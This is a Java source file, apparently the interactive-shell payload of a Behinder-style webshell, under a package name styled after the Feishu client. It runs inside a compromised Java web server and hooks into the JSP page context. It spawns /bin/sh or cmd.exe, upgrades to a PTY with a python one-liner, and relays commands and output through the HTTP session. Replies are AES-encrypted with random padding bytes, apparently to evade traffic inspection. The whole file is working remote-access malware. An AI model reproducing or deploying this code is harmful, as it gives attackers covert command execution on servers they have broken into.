package com.feishu.client.payload.java;

import com.unboundid.util.StaticUtils;
import java.io.BufferedReader;
import java.io.BufferedWriter;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.io.OutputStreamWriter;
import java.lang.reflect.Method;
import java.nio.charset.Charset;
import java.util.Enumeration;
import java.util.HashMap;
import java.util.Map;
import java.util.Random;
import javax.crypto.Cipher;
import javax.crypto.spec.SecretKeySpec;
import com.feishu.client.core.AppConstants;

public class RealCMD implements Runnable {
    public static String bashPath;
    public static String type;
    public static String cmd;
    public static String whatever;
    private Object Request;
    private Object Response;
    private Object Session;

    /**
     * 作为入口方法接收上下文并触发结果写出。
     *
     * @param obj obj 参数
     * @return 处理后的结果数据
     */
    public boolean equals(Object obj) {
        Map<String, String> result = new HashMap<>();
        try {
            try {
                fillContext(obj);
                result.put("msg", runCmd());
                result.put("status", "success");
                try {
                    Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                    Method write = so.getClass().getMethod("write", byte[].class);
                    if (result.get("msg") == null) {
                        result.put("msg", "");
                    }
                    write.invoke(so, Encrypt(buildJson(result, true).getBytes("UTF-8")));
                    so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
                    so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
                    return true;
                } catch (Exception e) {
                    return true;
                }
            } catch (Throwable th) {
                try {
                    Object so2 = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                    Method write2 = so2.getClass().getMethod("write", byte[].class);
                    if (result.get("msg") == null) {
                        result.put("msg", "");
                    }
                    write2.invoke(so2, Encrypt(buildJson(result, true).getBytes("UTF-8")));
                    so2.getClass().getMethod("flush", new Class[0]).invoke(so2, new Object[0]);
                    so2.getClass().getMethod("close", new Class[0]).invoke(so2, new Object[0]);
                } catch (Exception e2) {
                }
                throw th;
            }
        } catch (Exception e3) {
            result.put("status", "fail");
            result.put("msg", e3.getMessage());
            try {
                Object so3 = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                Method write3 = so3.getClass().getMethod("write", byte[].class);
                if (result.get("msg") == null) {
                    result.put("msg", "");
                }
                write3.invoke(so3, Encrypt(buildJson(result, true).getBytes("UTF-8")));
                so3.getClass().getMethod("flush", new Class[0]).invoke(so3, new Object[0]);
                so3.getClass().getMethod("close", new Class[0]).invoke(so3, new Object[0]);
                return true;
            } catch (Exception e4) {
                return true;
            }
        }
    }

    public RealCMD(Object session) {
        this.Session = session;
    }

    public RealCMD() {
    }

    /**
     * 运行 runCmd 相关数据或状态。
     *
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public String runCmd() throws Exception {
        String result = "";
        if (type.equals(AppConstants.ACTION_CREATE)) {
            sessionSetAttribute(this.Session, "working", true);
            new Thread(new RealCMD(this.Session)).start();
        } else if (type.equals("read")) {
            ByteArrayOutputStream output = (ByteArrayOutputStream) sessionGetAttribute(this.Session, AppConstants.FIELD_OUTPUT);
            result = new String(output.toByteArray());
            output.reset();
        } else if (type.equals("write")) {
            String input = new String(base64decode(cmd));
            BufferedWriter writer = (BufferedWriter) sessionGetAttribute(this.Session, "writer");
            writer.write(input);
            writer.flush();
        } else if (type.equals("stop")) {
            Process process = (Process) sessionGetAttribute(this.Session, "process");
            process.destroy();
        }
        return result;
    }

    /**
     * 运行 run 相关数据或状态。
     *
     */
    @Override // java.lang.Runnable
    public void run() {
        ProcessBuilder builder;
        Charset osCharset = Charset.forName(System.getProperty("sun.jnu.encoding"));
        StringBuilder output = new StringBuilder();
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        try {
            String os = System.getProperty("os.name").toLowerCase();
            if (os.indexOf("windows") >= 0) {
                if (bashPath == null) {
                    bashPath = "c:/windows/system32/cmd.exe";
                }
                builder = new ProcessBuilder(bashPath);
            } else {
                if (bashPath == null) {
                    bashPath = "/bin/sh";
                }
                builder = new ProcessBuilder(bashPath);
                Map<String, String> envs = builder.environment();
                envs.put("TERM", "xterm");
            }
            builder.redirectErrorStream(true);
            Process process = builder.start();
            OutputStream stdin = process.getOutputStream();
            InputStream stdout = process.getInputStream();
            BufferedReader reader = new BufferedReader(new InputStreamReader(stdout, osCharset));
            BufferedWriter writer = new BufferedWriter(new OutputStreamWriter(stdin));
            sessionSetAttribute(this.Session, "reader", reader);
            sessionSetAttribute(this.Session, "writer", writer);
            sessionSetAttribute(this.Session, AppConstants.FIELD_OUTPUT, bos);
            sessionSetAttribute(this.Session, "process", process);
            if (os.indexOf("windows") < 0) {
                String spawn = String.format("python -c 'import pty; pty.spawn(\"%s\")'", bashPath);
                writer.write(spawn + StaticUtils.EOL_LF);
                writer.flush();
            }
            while (true) {
                int data = stdout.read();
                if (data != -1) {
                    bos.write(data);
                } else {
                    return;
                }
            }
        } catch (IOException e) {
            output.append(e.getMessage());
        }
    }

    /**
     * 构建 buildJson 相关数据或状态。
     *
     * @param entity entity 参数
     * @param encode encode 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private String buildJson(Map<String, String> entity, boolean encode) throws Exception {
        StringBuilder sb = new StringBuilder();
        String version = System.getProperty("java.version");
        sb.append("{");
        for (String key : entity.keySet()) {
            sb.append("\"" + key + "\":\"");
            String value = entity.get(key).toString();
            if (encode) {
                if (version.compareTo("1.9") >= 0) {
                    getClass();
                    Class<?> cls = Class.forName("java.util.Base64");
                    Object Encoder = cls.getMethod("getEncoder", null).invoke(cls, null);
                    value = (String) Encoder.getClass().getMethod("encodeToString", byte[].class).invoke(Encoder, value.getBytes("UTF-8"));
                } else {
                    getClass();
                    Object Encoder2 = Class.forName("sun.misc.BASE64Encoder").newInstance();
                    value = ((String) Encoder2.getClass().getMethod("encode", byte[].class).invoke(Encoder2, value.getBytes("UTF-8"))).replace(StaticUtils.EOL_LF, "").replace("\r", "");
                }
            }
            sb.append(value);
            sb.append("\",");
        }
        if (sb.toString().endsWith(",")) {
            sb.setLength(sb.length() - 1);
        }
        sb.append("}");
        return sb.toString();
    }

    /**
     * 处理 base64decode 业务逻辑。
     *
     * @param text text 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private byte[] base64decode(String text) throws Exception {
        String version = System.getProperty("java.version");
        byte[] result = null;
        try {
            if (version.compareTo("1.9") >= 0) {
                getClass();
                Class<?> cls = Class.forName("java.util.Base64");
                Object Decoder = cls.getMethod("getDecoder", null).invoke(cls, null);
                result = (byte[]) Decoder.getClass().getMethod("decode", String.class).invoke(Decoder, text);
            } else {
                getClass();
                Object Decoder2 = Class.forName("sun.misc.BASE64Decoder").newInstance();
                result = (byte[]) Decoder2.getClass().getMethod("decodeBuffer", String.class).invoke(Decoder2, text);
            }
        } catch (Exception e) {
        }
        return result;
    }

    /**
     * 加密 Encrypt 相关数据或状态。
     *
     * @param bs bs 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private byte[] Encrypt(byte[] bs) throws Exception {
        String key = this.Session.getClass().getMethod("getAttribute", String.class).invoke(this.Session, "u").toString();
        byte[] raw = key.getBytes("utf-8");
        SecretKeySpec skeySpec = new SecretKeySpec(raw, AppConstants.AES_ALGORITHM);
        Cipher cipher = Cipher.getInstance("AES/ECB/PKCS5Padding");
        cipher.init(1, skeySpec);
        byte[] encrypted = cipher.doFinal(bs);
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        bos.write(encrypted);
        bos.write(getMagic());
        return bos.toByteArray();
    }

    /**
     * 填充 fillContext 相关数据或状态。
     *
     * @param obj obj 参数
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private void fillContext(Object obj) throws Exception {
        if (obj.getClass().getName().indexOf("PageContext") >= 0) {
            this.Request = obj.getClass().getMethod("getRequest", new Class[0]).invoke(obj, new Object[0]);
            this.Response = obj.getClass().getMethod("getResponse", new Class[0]).invoke(obj, new Object[0]);
            this.Session = obj.getClass().getMethod("getSession", new Class[0]).invoke(obj, new Object[0]);
        } else {
            Map<String, Object> objMap = (Map) obj;
            this.Session = objMap.get("session");
            this.Response = objMap.get("response");
            this.Request = objMap.get("request");
        }
        this.Response.getClass().getMethod("setCharacterEncoding", String.class).invoke(this.Response, "UTF-8");
    }

    /**
     * 处理 sessionGetAttribute 业务逻辑。
     *
     * @param session session 参数
     * @param key key 参数
     * @return 处理后的结果数据
     */
    private Object sessionGetAttribute(Object session, String key) {
        Object result = null;
        try {
            result = session.getClass().getMethod("getAttribute", String.class).invoke(session, key);
        } catch (Exception e) {
        }
        return result;
    }

    /**
     * 处理 sessionSetAttribute 业务逻辑。
     *
     * @param session session 参数
     * @param key key 参数
     * @param value value 参数
     */
    private void sessionSetAttribute(Object session, String key, Object value) {
        try {
            session.getClass().getMethod("setAttribute", String.class, Object.class).invoke(session, key, value);
        } catch (Exception e) {
        }
    }

    /**
     * 处理 sessionGetAttributeNames 业务逻辑。
     *
     * @param session session 参数
     * @return 处理后的结果数据
     */
    private Enumeration sessionGetAttributeNames(Object session) {
        Enumeration result = null;
        try {
            result = (Enumeration) session.getClass().getMethod("getAttributeNames", new Class[0]).invoke(session, new Object[0]);
        } catch (Exception e) {
        }
        return result;
    }

    /**
     * 处理 sessionRemoveAttribute 业务逻辑。
     *
     * @param session session 参数
     * @param key key 参数
     */
    private void sessionRemoveAttribute(Object session, String key) {
        try {
            session.getClass().getMethod("removeAttribute", new Class[0]).invoke(session, key);
        } catch (Exception e) {
        }
    }

    /**
     * 获取 getMagic 相关数据或状态。
     *
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private byte[] getMagic() throws Exception {
        String key = this.Session.getClass().getMethod("getAttribute", String.class).invoke(this.Session, "u").toString();
        int magicNum = Integer.parseInt(key.substring(0, 2), 16) % 16;
        Random random = new Random();
        byte[] buf = new byte[magicNum];
        for (int i = 0; i < buf.length; i++) {
            buf[i] = (byte) random.nextInt(256);
        }
        return buf;
    }
}
